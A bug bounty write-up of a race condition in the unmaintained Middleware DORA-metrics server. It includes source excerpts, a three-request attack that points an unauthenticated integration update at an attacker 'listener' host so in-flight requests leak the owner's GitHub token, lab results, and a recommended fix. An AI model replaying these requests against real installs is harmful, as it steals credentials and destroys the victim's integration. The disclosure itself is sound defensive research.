---
title: 'This Repo Is No Longer Maintained. It Still Leaks the GitHub Token It Hides'
date: '2026-12-27T20:00:00+07:00'
lastmod: '2026-12-27T20:00:00+07:00'
draft: false
url: /middleware-hands-over-its-hidden-github-token/
author: "Hasyim Asy'ari"
categories:
- Bug Bounty
tags:
- middleware
- dora
- toctou
- race condition
- ssrf
- slopresearch
description: The project is marked no longer maintained, and it still hands an unauthenticated caller the GitHub token it keeps encrypted and never shows.
cover:
  image: cover.png
  alt: 'An unmaintained Middleware install still leaks the GitHub token it hides'
  relative: true
authors:
- hasyim
---

This began as housekeeping. I was re-running an automated pass over bug bounty targets I had reported to before, and Middleware was on the list because it paid a small bounty on an earlier report. The pass flagged its self-hosted code, and only after I had the finding did I read that the project is now marked no longer maintained.

Middleware stores a GitHub or GitLab personal access token so it can read your repositories and build DORA metrics. It keeps that token encrypted in the database and never shows it in the interface. A caller with no account can still read it.

The whole bug is timing. The server decrypts the token once at the start of a request, then asks the database for the integration host again before every outgoing call. Change the host while a repository request is still running, and the next call carries the owner's token to a host the caller picks.

I will give the limits first. I tested this on local production builds with a synthetic token and a stand-in for GitHub. The caller needs network access to the web server, and the owner must have linked GitHub. The attack also rewrites the stored integration, so it is loud.

<details>
<summary><strong>Finding at a glance</strong></summary>
<p><strong>Product:</strong> Middleware (middlewarehq/middleware), main at 844eb42, and release 0.3.1</p>
<p><strong>Component:</strong> <code>GET /api/internal/{org}/git_org_repos</code> and <code>git_provider_org</code>, with <code>POST /api/resources/orgs/{org}/integration</code></p>
<p><strong>Class:</strong> CWE-367 time-of-check time-of-use, and CWE-306 missing authentication for a critical function</p>
<p><strong>Attacker needs:</strong> a route to the web server (port 3333 by default), and GitHub linked on the install</p>
<p><strong>Attacker gets:</strong> the owner's stored provider token, in plain text</p>
<p><strong>Severity in my report:</strong> High, CVSS 3.1 7.0, <code>CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:L/A:L</code></p>
<p><strong>Status:</strong> reported 27 December 2026; both published addresses bounced; the maintainer already has an open pull request marking the project no longer maintained</p>
</details>

I used no Middleware account. The build is the project's own production build, a local server answered in place of GitHub, and the tokens are lab data. The runs had no route to the internet.

## The token it never shows you

A self-hosted Middleware can point at GitHub Enterprise, so the integration stores a `custom_domain` next to the token. Both live in one row, written by one route. That route asks for no login and checks no domain.

```js
// pages/api/resources/orgs/[org_id]/integration.ts
endpoint.handle.POST(postSchema, async (req, res) => {
  const { org_id, provider, the_good_stuff, meta_data } = req.payload;
  await db('Integration').insert({
    access_token_enc_chunks: enc(the_good_stuff),   // the token
    provider_meta: meta_data,                       // holds custom_domain
    name: provider, org_id, updated_at: new Date()
  }).onConflict(INTEGRATION_CONFLICT_COLUMNS).merge();
  res.send({ status: 'OK' });
});
```

The schema marks `the_good_stuff` as required, and the upsert merges on conflict. So the only way to change `custom_domain` is to write the token column at the same time. The caller does not know the owner's token, so that column gets a junk value. Hold that thought, because it is why the attack damages the install.

## Two reads, one gap

The repository listing decrypts the token once, then loops over pages.

```js
// pages/api/internal/[org_id]/git_org_repos.ts
const token = await getGithubToken(org_id);   // decrypt once, keep for the request
do {
  const { repos, pageInfo } = await fetchRepos({ provider, token, org, after });
  after = pageInfo?.endCursor ?? null;
} while (pageInfo?.hasNextPage);
```

Each page builds its URL fresh from the database.

```js
// fetchRepos
const graphqlUrl = await getGitHubGraphQLUrl();   // reads custom_domain again, every page
await fetch(graphqlUrl, { headers: { Authorization: `bearer ${token}` } });
```

```js
// pages/api/internal/[org_id]/utils.ts
export const getGitHubGraphQLUrl = async () => {
  const customDomain = await getGitHubCustomDomain();     // straight from the DB row
  return customDomain ? `${customDomain}/api/graphql` : `${DEFAULT_GH_URL}/graphql`;
};
```

The token is read once and kept in memory. The host is read on every page. A write that lands between those two reads sends a token the request already holds to a host the request has not seen yet.

![One request reads the token once and the host on every page, so a host change in the gap redirects the token](flow.png)

## No login stands in the way

None of these routes checks a session. The missing authentication is already public in [issue 662](https://github.com/middlewarehq/middleware/issues/662). This report is about the token behind it: stored encrypted, never returned by any route, and still reachable.

The session route hands an anonymous caller the organisation id it needs for the other two requests.

```
GET /api/auth/session        ->  200, { "org": { "id": "..." } }
```

## The attack, in three requests

The caller reads the organisation id, starts a listing of a public organisation with many repositories, and flips the host while the pages are still loading. The listener is any host the server can reach, such as a Burp Collaborator or interactsh address.

```
GET  /api/auth/session
GET  /api/internal/{org}/git_org_repos?provider=github&org=big-public-org&select_all=true
POST /api/resources/orgs/{org}/integration
     {"provider":"github","the_good_stuff":"attacker-value",
      "meta_data":{"custom_domain":"http://listener"}}
```

The pages that were already in flight read the new host and send the owner's token to it.

```
listener receives:  POST /api/graphql   Authorization: bearer <OWNER TOKEN>
```

![Lab run on a local production build: the token reaches the attacker in five of five runs, both controls stay at zero](evidence.png)

<figure>
  <video controls muted playsinline preload="none" poster="poster.png" style="width:100%;border-radius:12px">
    <source src="poc.mp4" type="video/mp4">
  </video>
  <figcaption>Screen recording of the lab run. The attacker machine listens, lists a large organisation, swaps the integration host while that request is still loading, and the owner's token arrives on the listener.</figcaption>
</figure>

## Search works without a big organisation

The listing needs an organisation with enough repositories to span several pages. The repository search needs none. A search by URL first probes a REST endpoint with no token, and only on a 404 does it fall back to a GraphQL call that carries the token.

That first probe takes a moment, and that moment is the gap. Firing a few dozen searches at once and flipping the host in the middle lands several of them in the window. On the build I tested it hit in five of five runs, and still did when the stand-in GitHub answered in 20 ms.

## The controls say it is the timing

I ran the same listing two more ways on the same build. With no host change, the token went only to the real GitHub host, zero of five runs to the listener. With the host changed before the listing started, the request used the attacker value from the beginning, so the owner's token never moved, again zero of five. The leak needs the change to land during the request, not before it and not after.

## It breaks the integration it steals from

Because the write that moves the host also overwrites the token column with a junk value, the row left behind holds the attacker's value and the attacker's host. The owner's real token is gone from the database, even though the running request already carried the real one out.

Middleware then syncs with a junk token until someone links GitHub again. There is no quiet version of this in the current code. You cannot move the host without rewriting the token, and you do not hold the owner's token to write it back. This is why I kept every run on installs I own, and why nobody should point it at an install they do not.

## What stops it

- **Binding to loopback:** the contributor `docker-compose.yml` publishes the ports on `127.0.0.1` only, and the attack cannot reach that from another machine. The end-user `docker run` in the README publishes port 3333 on every address.
- **A firewall in front of 3333:** it should stop the network path. I had none in the lab.
- **A reverse proxy that adds authentication:** the routes have none of their own, so a login in front closes the whole class.

I also tried to reach a loopback install from a web page the owner opens, by rebinding a name to 127.0.0.1. An automated Chrome for Testing 159 stopped it with its local network check, and the token arrived only when I turned that check off. I did not test other browsers.

## The same unchecked domain reaches internal services

The missing domain check has a second effect, which I reported as a separate medium finding. Because `custom_domain` is never validated, the same unauthenticated POST makes the server send requests to any host and port the caller names, and the responses tell the caller which internal ports answer. One parameter, two problems.

## The fix, and what to do now

Read the token and its host from the same row once, and reuse both for every page of the request. Validate the domain on the server: https, a host name only, no loopback or link-local address. Put a login in front of the integration routes.

```diff
- const token = await getGithubToken(org_id)
- // per page, inside fetchRepos:
- const graphqlUrl = await getGitHubGraphQLUrl()   // re-reads custom_domain
+ const { token, customDomain } = await getGithubIntegration(org_id)   // once
+ // reuse customDomain for every page of this request
```

The project is open source and marked no longer maintained, so a vendor patch may never come. If you run Middleware, keep ports 3333, 9696 and 9697 off the network, put authentication in front of it, and treat any linked token as exposed if the port was ever reachable. If you depend on it, a fork that applies the change above is the durable answer.

## Timeline

- **2 April 2026:** [issue 695](https://github.com/middlewarehq/middleware/issues/695) asks whether the project is still maintained, and the maintainer answers that it is.
- **7 December 2026:** [pull request 709](https://github.com/middlewarehq/middleware/pull/709) is opened to mark the project as no longer maintained.
- **27 December 2026:** I reproduce both findings on local builds and email the report. The address in SECURITY.md and the co-founder address both bounce.

## References

- [middlewarehq/middleware](https://github.com/middlewarehq/middleware), the source, Apache 2.0
- [issue 662](https://github.com/middlewarehq/middleware/issues/662), the public missing-authentication report
- [CWE-367: Time-of-check Time-of-use Race Condition](https://cwe.mitre.org/data/definitions/367.html)
- [CWE-306: Missing Authentication for Critical Function](https://cwe.mitre.org/data/definitions/306.html)
- [Chrome: Local Network Access](https://developer.chrome.com/blog/local-network-access), the browser check that stopped the rebinding path
